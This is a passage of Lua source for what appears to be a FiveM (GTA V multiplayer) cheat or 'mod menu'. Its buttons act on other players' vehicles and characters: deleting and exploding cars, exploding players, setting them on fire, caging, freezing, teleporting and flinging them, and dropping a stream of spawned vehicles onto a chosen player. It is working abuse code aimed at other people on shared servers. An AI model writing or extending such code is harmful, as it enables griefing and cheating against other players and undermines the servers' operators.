            selectedVehicleNameText:setText("Selected: " .. (selectedVehicleName ~= "" and selectedVehicleName or "None"))
        end)
    end
    
    if selectedVehiclePlateText and type(selectedVehiclePlateText) == "table" and selectedVehiclePlateText.setText then
        pcall(function()
            selectedVehiclePlateText:setText("Plate: " .. (selectedVehiclePlate ~= "" and selectedVehiclePlate or "None"))
        end)
    end
    
    if selectedVehicleOwnerText and type(selectedVehicleOwnerText) == "table" and selectedVehicleOwnerText.setText then
        pcall(function()
            selectedVehicleOwnerText:setText("Owner: " .. (selectedVehicleOwner ~= "" and selectedVehicleOwner or "None"))
        end)
    end
end

-- Function to update vehicle list display
local function UpdateVehicleList()
    nearbyVehicles = GetNearbyVehicles()
    
    -- Only update UI if vehicle count changed or selected vehicle is gone
    local shouldUpdate = false
    
    if #nearbyVehicles ~= lastVehicleCount then
        shouldUpdate = true
        lastVehicleCount = #nearbyVehicles
    end
    
    -- Check if selected vehicle still exists
    if selectedVehicleEntity and not DoesEntityExist(selectedVehicleEntity) then
        selectedVehicleEntity = nil
        selectedVehicleName = ""
        selectedVehiclePlate = ""
        selectedVehicleOwner = ""
        shouldUpdate = true
    end
    
    if shouldUpdate then
        -- Clear old UI elements
        ClearVehicleListUI()
        
        -- Create new buttons for each vehicle
        for i, veh in ipairs(nearbyVehicles) do
            if i <= 8 then -- Limit to 8 vehicles to prevent UI overflow
                local buttonText = string.format("%s [%s] (%.1fm) - %s", veh.name, veh.plate, veh.distance, veh.owner)
                local button = MachoMenuButton(VehicleListGroup1, buttonText, function()
                    selectedVehicleEntity = veh.entity
                    selectedVehicleName = veh.name
                    selectedVehiclePlate = veh.plate
                    selectedVehicleOwner = veh.owner
                    
                    pcall(function()
                        TriggerEvent(Notification_Event, {type = 'success', msg = 'Selected: ' .. selectedVehicleName .. ' [' .. selectedVehiclePlate .. ']'})
                    end)
                    
                    UpdateSelectedVehicleDisplay()
                end)
                
                if button then
                    table.insert(vehicleListUI, button)
                end
            end
        end
    end
    
    -- Update selected vehicle info if it still exists
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        local model = GetEntityModel(selectedVehicleEntity)
        selectedVehicleName = GetDisplayNameFromVehicleModel(model) or "Unknown"
        selectedVehiclePlate = GetVehicleNumberPlateText(selectedVehicleEntity) or "Unknown"
        selectedVehicleOwner = GetVehicleOwnerInfo(selectedVehicleEntity)
        
        -- Clean up the plate text
        selectedVehiclePlate = string.gsub(selectedVehiclePlate, "^%s*(.-)%s*$", "%1")
    end
    
    UpdateSelectedVehicleDisplay()
end

-- Vehicle list refresh thread
local function StartVehicleListThread()
    vehicleListActive = true
    if vehicleListThread then
        vehicleListActive = false
        Wait(100)
    end
    
    vehicleListThread = CreateThread(function()
        while vehicleListActive do
            pcall(function()
                UpdateVehicleList()
            end)
            Wait(vehicleListRefreshRate)
        end
    end)
end

local function StopVehicleListThread()
    vehicleListActive = false
    if vehicleListThread then
        vehicleListThread = nil
    end
end

-- Vehicle Selection Group Controls
MachoMenuText(VehicleListGroup1, "Nearby Vehicles (Auto-updating):")

-- Manual refresh button
MachoMenuButton(VehicleListGroup1, "Manual Refresh", function()
    lastVehicleCount = -1 -- Force refresh
    UpdateVehicleList()
    pcall(function()
        TriggerEvent(Notification_Event, {type = 'inform', msg = 'Vehicle list refreshed! Found ' .. #nearbyVehicles .. ' vehicles'})
    end)
end)

-- Quick select closest vehicle
MachoMenuButton(VehicleListGroup1, "Select Closest Vehicle", function()
    nearbyVehicles = GetNearbyVehicles()
    if #nearbyVehicles > 0 then
        selectedVehicleEntity = nearbyVehicles[1].entity
        selectedVehicleName = nearbyVehicles[1].name
        selectedVehiclePlate = nearbyVehicles[1].plate
        selectedVehicleOwner = nearbyVehicles[1].owner
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Selected: ' .. selectedVehicleName .. ' [' .. selectedVehiclePlate .. ']'})
        end)
        UpdateSelectedVehicleDisplay()
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicles nearby'})
        end)
    end
end)

-- Display selected vehicle info
selectedVehicleNameText = MachoMenuText(VehicleListGroup1, "Selected: None")
selectedVehiclePlateText = MachoMenuText(VehicleListGroup1, "Plate: None")
selectedVehicleOwnerText = MachoMenuText(VehicleListGroup1, "Owner: None")

-- Auto-refresh toggle
MachoMenuCheckbox(VehicleListGroup1, "Auto-Refresh (2s interval)",
    function()
        StartVehicleListThread()
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Auto-refresh enabled'})
        end)
    end,
    function()
        StopVehicleListThread()
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'inform', msg = 'Auto-refresh disabled'})
        end)
    end
)

-- Vehicle Actions Group Controls
MachoMenuText(VehicleListGroup2, "Vehicle Actions:")

MachoMenuButton(VehicleListGroup2, "Delete Vehicle", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        -- Simple method: Hide the vehicle and move it far away
        SetEntityVisible(selectedVehicleEntity, false, false)
        SetEntityCollision(selectedVehicleEntity, false, false)
        SetEntityCoords(selectedVehicleEntity, 0.0, 0.0, -100.0, false, false, false, false)
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle deleted!'})
        end)
        
        selectedVehicleEntity = nil
        selectedVehicleName = ""
        selectedVehiclePlate = ""
        selectedVehicleOwner = ""
        UpdateSelectedVehicleDisplay()
        
        -- Force refresh the list
        lastVehicleCount = -1
        UpdateVehicleList()
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Remove 4 Doors + Open Trunk", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        -- Remove all 4 doors
        SetVehicleDoorBroken(selectedVehicleEntity, 0, true) -- Front Left
        SetVehicleDoorBroken(selectedVehicleEntity, 1, true) -- Front Right
        SetVehicleDoorBroken(selectedVehicleEntity, 2, true) -- Rear Left
        SetVehicleDoorBroken(selectedVehicleEntity, 3, true) -- Rear Right
        
        -- Open trunk
        SetVehicleDoorOpen(selectedVehicleEntity, 5, false, false) -- Trunk
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Doors removed and trunk opened!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Explode Vehicle", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        local coords = GetEntityCoords(selectedVehicleEntity)
        AddExplosion(coords.x, coords.y, coords.z, 1, 1000.0, true, false, 1.0)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle exploded!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Unlock Vehicle", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        SetVehicleDoorsLocked(selectedVehicleEntity, 1) -- Unlocked
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle unlocked!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Lock Vehicle", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        SetVehicleDoorsLocked(selectedVehicleEntity, 2) -- Locked
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle locked!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Kill Engine", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        SetVehicleEngineOn(selectedVehicleEntity, false, true, true)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Engine killed!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Start Engine", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        SetVehicleEngineOn(selectedVehicleEntity, true, true, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Engine started!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Fix Vehicle", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        SetVehicleFixed(selectedVehicleEntity)
        SetVehicleDirtLevel(selectedVehicleEntity, 0.0)
        SetVehicleEngineHealth(selectedVehicleEntity, 1000.0)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle fully repaired!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Throw Vehicle", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        local playerPed = PlayerPedId()
        local playerCoords = GetEntityCoords(playerPed)
        local vehCoords = GetEntityCoords(selectedVehicleEntity)
        local direction = vehCoords - playerCoords
        local normalizedDir = direction / (#direction + 0.01)
        
        ApplyForceToEntity(selectedVehicleEntity, 1, 
            normalizedDir.x * 100, 
            normalizedDir.y * 100, 
            50.0, -- Upward force
            0.0, 0.0, 0.0, 0, false, true, true, false, true)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle thrown!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Burst All Tires", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        for i = 0, 7 do -- All wheels
            SetVehicleTyreBurst(selectedVehicleEntity, i, true, 1000.0)
        end
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'All tires burst!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Teleport to Vehicle", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        local vehCoords = GetEntityCoords(selectedVehicleEntity)
        local playerPed = PlayerPedId()
        SetEntityCoords(playerPed, vehCoords.x + 2.0, vehCoords.y, vehCoords.z, false, false, false, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Teleported to vehicle!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

MachoMenuButton(VehicleListGroup2, "Bring Vehicle to Me", function()
    if selectedVehicleEntity and DoesEntityExist(selectedVehicleEntity) then
        local playerPed = PlayerPedId()
        local playerCoords = GetEntityCoords(playerPed)
        local playerHeading = GetEntityHeading(playerPed)
        
        -- Get a position in front of the player
        local forwardVector = GetEntityForwardVector(playerPed)
        local spawnX = playerCoords.x + (forwardVector.x * 5.0)
        local spawnY = playerCoords.y + (forwardVector.y * 5.0)
        local spawnZ = playerCoords.z
        
        SetEntityCoords(selectedVehicleEntity, spawnX, spawnY, spawnZ, false, false, false, false)
        SetEntityHeading(selectedVehicleEntity, playerHeading)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle brought to you!'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
        end)
    end
end)

-- Initialize the vehicle list when the tab is first opened
CreateThread(function()
    Wait(2000) -- Wait longer for menu to fully load
    pcall(function()
        UpdateVehicleList() -- Initial population of vehicle list
    end)
end)

-- Player Selection List (add this near your menu setup)
local function UpdatePlayerListUI()
    -- Clear old UI
    if playerListUI then
        for _, ui in ipairs(playerListUI) do
            if ui and type(ui) == "table" and ui.destroy then
                pcall(function() ui:destroy() end)
            end
        end
    end
    playerListUI = {}

    -- Get nearby players
    local players = GetActivePlayers()
    local localPed = PlayerPedId()
    local localCoords = GetEntityCoords(localPed)
    for _, playerId in ipairs(players) do
        if playerId ~= PlayerId() then
            local ped = GetPlayerPed(playerId)
            if DoesEntityExist(ped) then
                local name = GetPlayerName(playerId) or "Unknown"
                local serverId = GetPlayerServerId(playerId)
                local coords = GetEntityCoords(ped)
                local dist = #(localCoords - coords)
                local btnText = string.format("%s [ID:%d] (%.1fm)", name, serverId, dist)
                local btn = MachoMenuButton(PlayerListGroup1, btnText, function()
                    selectedPlayerEntity = ped
                    selectedPlayerName = name
                    selectedPlayerId = playerId
                    selectedPlayerServerId = serverId
                    TriggerEvent(Notification_Event, {type = 'success', msg = 'Selected: ' .. name .. ' [ID:' .. serverId .. ']'})
                end)
                table.insert(playerListUI, btn)
            end
        end
    end
end

-- Call this function when opening the Player List tab, or add a refresh button:
MachoMenuButton(PlayerListGroup1, "Refresh Player List", function()
    UpdatePlayerListUI()
end)

-- Optionally, auto-refresh every few seconds:
CreateThread(function()
    while true do
        Wait(3000)
        UpdatePlayerListUI()
    end
end)

-- Player Actions Group Controls

MachoMenuButton(PlayerListGroup2, "Teleport to Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local playerCoords = GetEntityCoords(selectedPlayerEntity)
        local localPlayerPed = PlayerPedId()
        SetEntityCoords(localPlayerPed, playerCoords.x + 2.0, playerCoords.y, playerCoords.z, false, false, false, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Teleported to ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected or player no longer exists'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Spectate Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        NetworkSetInSpectatorMode(true, selectedPlayerEntity)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Spectating ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected or player no longer exists'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Stop Spectating", function()
    NetworkSetInSpectatorMode(false, PlayerPedId())
    pcall(function()
        TriggerEvent(Notification_Event, {type = 'inform', msg = 'Stopped spectating'})
    end)
end)

MachoMenuButton(PlayerListGroup2, "Get Player Info", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local playerCoords = GetEntityCoords(selectedPlayerEntity)
        local localPlayerCoords = GetEntityCoords(PlayerPedId())
        local distance = #(playerCoords - localPlayerCoords)
        local health = GetEntityHealth(selectedPlayerEntity)
        local maxHealth = GetEntityMaxHealth(selectedPlayerEntity)
        
        local info = string.format(
            "Name: %s | ID: %d | Server ID: %d | Distance: %.1fm | Health: %d/%d",
            selectedPlayerName, selectedPlayerId, selectedPlayerServerId, 
            distance, health, maxHealth
        )
        
        print("[Player Info] " .. info)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'inform', msg = 'Player info printed to console (F8)'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Explode Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local coords = GetEntityCoords(selectedPlayerEntity)
        AddExplosion(coords.x, coords.y, coords.z, 1, 1000.0, true, false, 1.0)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Exploded ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Launch Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        ApplyForceToEntity(selectedPlayerEntity, 1, 0.0, 0.0, 1000.0, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Launched ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Set Player on Fire", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        StartEntityFire(selectedPlayerEntity)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Set ' .. selectedPlayerName .. ' on fire'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

local spawnedCages = {}

MachoMenuButton(PlayerListGroup2, "Cage Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local playerCoords = GetEntityCoords(selectedPlayerEntity)
        local playerId = NetworkGetPlayerIndexFromPed(selectedPlayerEntity)

        if spawnedCages[playerId] and DoesEntityExist(spawnedCages[playerId]) then
            TriggerEvent(Notification_Event, { type = 'error', msg = 'Player is already caged!' })
            return
        end

        local cageModel = GetHashKey("prop_container_ld_pu")
        RequestModel(cageModel)

        local timeout = 0
        while not HasModelLoaded(cageModel) and timeout < 100 do
            Wait(10)
            timeout = timeout + 1
        end

        if not HasModelLoaded(cageModel) then
            TriggerEvent(Notification_Event, { type = 'error', msg = 'Failed to load cage model' })
            return
        end

        local cageObject = CreateObject(cageModel, playerCoords.x, playerCoords.y, playerCoords.z - 1.0, true, false, false)
        SetEntityAsMissionEntity(cageObject, true, true)
        spawnedCages[playerId] = cageObject

        TriggerEvent(Notification_Event, { type = 'success', msg = 'Caged ' .. selectedPlayerName })
    else
        TriggerEvent(Notification_Event, { type = 'error', msg = 'No player selected' })
    end
end)

MachoMenuButton(PlayerListGroup2, "Bring Player to Me", function()
    -- Ensure selected player entity exists and is valid
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local localPlayerPed = PlayerPedId()
        local localPlayerCoords = GetEntityCoords(localPlayerPed)
        local localPlayerHeading = GetEntityHeading(localPlayerPed)
        local forwardVector = GetEntityForwardVector(localPlayerPed)

        -- Calculate spawn position slightly in front of the local player
        local spawnX = localPlayerCoords.x + (forwardVector.x * 2.5)
        local spawnY = localPlayerCoords.y + (forwardVector.y * 2.5)
        local spawnZ = localPlayerCoords.z + 0.5

        -- Request control in case the entity belongs to another player
        if not NetworkHasControlOfEntity(selectedPlayerEntity) then
            NetworkRequestControlOfEntity(selectedPlayerEntity)
        end

        -- Move the target player ped
        SetEntityCoords(selectedPlayerEntity, spawnX, spawnY, spawnZ, false, false, false, true)
        SetEntityHeading(selectedPlayerEntity, localPlayerHeading + 180.0)

        -- Success notification
        pcall(function()
            TriggerEvent(Notification_Event, {
                type = 'success',
                msg = ('Brought %s to you!'):format(selectedPlayerName or 'player')
            })
        end)
    else
        -- Error notification if no valid player selected
        pcall(function()
            TriggerEvent(Notification_Event, {
                type = 'error',
                msg = 'No valid player selected!'
            })
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Attach to Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local localPlayerPed = PlayerPedId()
        
        -- Detach first if already attached
        DetachEntity(localPlayerPed, true, true)
        
        -- Attach to the selected player
        AttachEntityToEntity(localPlayerPed, selectedPlayerEntity, 0, 0.0, -1.0, 0.5, 0.0, 0.0, 0.0, false, false, false, false, 2, true)
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Attached to ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Detach from Player", function()
    local localPlayerPed = PlayerPedId()
    DetachEntity(localPlayerPed, true, true)
    pcall(function()
        TriggerEvent(Notification_Event, {type = 'inform', msg = 'Detached from player'})
    end)
end)

MachoMenuButton(PlayerListGroup2, "Copy Player Appearance", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local localPlayerPed = PlayerPedId()
        local targetModel = GetEntityModel(selectedPlayerEntity)
        
        -- Clone the player's appearance
        ClonePedToTarget(selectedPlayerEntity, localPlayerPed)
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Copied appearance of ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Freeze Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        FreezeEntityPosition(selectedPlayerEntity, true)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Frozen ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Unfreeze Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        FreezeEntityPosition(selectedPlayerEntity, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Unfrozen ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Make Player Invisible", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        SetEntityVisible(selectedPlayerEntity, false, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Made ' .. selectedPlayerName .. ' invisible'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Make Player Visible", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        SetEntityVisible(selectedPlayerEntity, true, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Made ' .. selectedPlayerName .. ' visible'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Ragdoll Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        SetPedToRagdoll(selectedPlayerEntity, 5000, 5000, 0, false, false, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Ragdolled ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Spin Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        CreateThread(function()
            for i = 1, 20 do -- Spin for 2 seconds
                local currentHeading = GetEntityHeading(selectedPlayerEntity)
                SetEntityHeading(selectedPlayerEntity, currentHeading + 18.0) -- 18 degrees per frame = full rotation
                Wait(100)
            end
        end)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Spinning ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Drop Player from Sky", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local coords = GetEntityCoords(selectedPlayerEntity)
        SetEntityCoords(selectedPlayerEntity, coords.x, coords.y, coords.z + 100.0, false, false, false, false)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Dropped ' .. selectedPlayerName .. ' from sky'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Fling Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        -- Apply random directional force
        local forceX = math.random(-50, 50)
        local forceY = math.random(-50, 50)
        local forceZ = math.random(20, 80)
        
        ApplyForceToEntity(selectedPlayerEntity, 1, forceX, forceY, forceZ, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Flung ' .. selectedPlayerName .. ' in random direction'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Spam Vehicles on Player (Headspam)", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local coords = GetEntityCoords(selectedPlayerEntity)
        local vehicleModels = {"Jugular"}

        CreateThread(function()
            for i = 1, 20 do
                local model = vehicleModels[math.random(#vehicleModels)]
                local hash = GetHashKey(model)
                
                RequestModel(hash)
                local timeout = 0
                while not HasModelLoaded(hash) and timeout < 50 do
                    Wait(1)
                    timeout = timeout + 1
                end
                
                if HasModelLoaded(hash) then
                    local vehicle = CreateVehicle(
                        hash, 
                        coords.x + math.random(-1,1),
                        coords.y + math.random(-1,1), 
                        coords.z + 10.0,
                        math.random(0, 360), 
                        true, 
                        false
                    )
                    
                    if DoesEntityExist(vehicle) then
                        SetVehicleEngineOn(vehicle, true, true, false)
                        SetEntityVelocity(vehicle, 0.0, 0.0, -50.0)
                    end

                    SetModelAsNoLongerNeeded(hash)
                end
                Wait(100)
            end
        end)

        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Headspam activated on ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Attach Prop to Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local propModels = {"prop_coffin_01"}
        local randomProp = propModels[math.random(#propModels)]
        local hash = GetHashKey(randomProp)
        
        RequestModel(hash)
        local timeout = 0
        while not HasModelLoaded(hash) and timeout < 50 do
            Wait(10)
            timeout = timeout + 1
        end
        
        if HasModelLoaded(hash) then
            local coords = GetEntityCoords(selectedPlayerEntity)
            local prop = CreateObject(hash, coords.x, coords.y, coords.z, true, false, false)
            
            if DoesEntityExist(prop) then
                -- Attach to head bone
                local headBone = GetPedBoneIndex(selectedPlayerEntity, 12844)
                AttachEntityToEntity(prop, selectedPlayerEntity, headBone, 0.0, 0.0, 0.2, 0.0, 0.0, 0.0, true, true, false, true, 1, true)
                
                pcall(function()
                    TriggerEvent(Notification_Event, {type = 'success', msg = 'Attached ' .. randomProp .. ' to ' .. selectedPlayerName})
                end)
            end
            
            SetModelAsNoLongerNeeded(hash)
        end
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Slap Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        -- Create a quick upward and sideways force to simulate a slap
        ApplyForceToEntity(selectedPlayerEntity, 1, math.random(-10, 10), math.random(-10, 10), math.random(5, 15), 0.0, 0.0, 0.0, 0, false, true, true, false, true)
        
        -- Make them ragdoll briefly
        SetPedToRagdoll(selectedPlayerEntity, 1000, 1000, 0, false, false, false)
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Slapped ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Rain Money on Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local coords = GetEntityCoords(selectedPlayerEntity)
        
        CreateThread(function()
            for i = 1, 20 do -- Create 20 money bags
                local moneyHash = GetHashKey("prop_money_bag_01")
                RequestModel(moneyHash)
                
                local timeout = 0
                while not HasModelLoaded(moneyHash) and timeout < 50 do
                    Wait(10)
                    timeout = timeout + 1
                end
                
                if HasModelLoaded(moneyHash) then
                    local offsetX = math.random(-3, 3)
                    local offsetY = math.random(-3, 3)
                    local money = CreateObject(moneyHash, coords.x + offsetX, coords.y + offsetY, coords.z + 15.0, true, false, false)
                    
                    if DoesEntityExist(money) then
                        SetEntityVelocity(money, math.random(-5, 5), math.random(-5, 5), math.random(-10, -20))
                    end
                    
                    SetModelAsNoLongerNeeded(moneyHash)
                end
                Wait(100)
            end
        end)
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Raining money on ' .. selectedPlayerName})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

MachoMenuButton(PlayerListGroup2, "Orbit Around Player", function()
    if selectedPlayerEntity and DoesEntityExist(selectedPlayerEntity) then
        local localPlayerPed = PlayerPedId()
        local isOrbiting = true
        
        CreateThread(function()
            local startTime = GetGameTimer()
            local orbitDuration = 10000 -- 10 seconds
            local radius = 5.0
            local speed = 2.0
            
            while isOrbiting and (GetGameTimer() - startTime) < orbitDuration do
                if DoesEntityExist(selectedPlayerEntity) then
                    local targetCoords = GetEntityCoords(selectedPlayerEntity)
                    local time = (GetGameTimer() - startTime) / 1000.0
                    local angle = time * speed
                    
                    local orbitX = targetCoords.x + (radius * math.cos(angle))
                    local orbitY = targetCoords.y + (radius * math.sin(angle))
                    local orbitZ = targetCoords.z + 2.0
                    
                    SetEntityCoords(localPlayerPed, orbitX, orbitY, orbitZ, false, false, false, false)
                    
                    -- Make player face the target
                    local directionX = targetCoords.x - orbitX
                    local directionY = targetCoords.y - orbitY
                    local heading = math.deg(math.atan2(directionY, directionX)) - 90.0
                    SetEntityHeading(localPlayerPed, heading)
                else
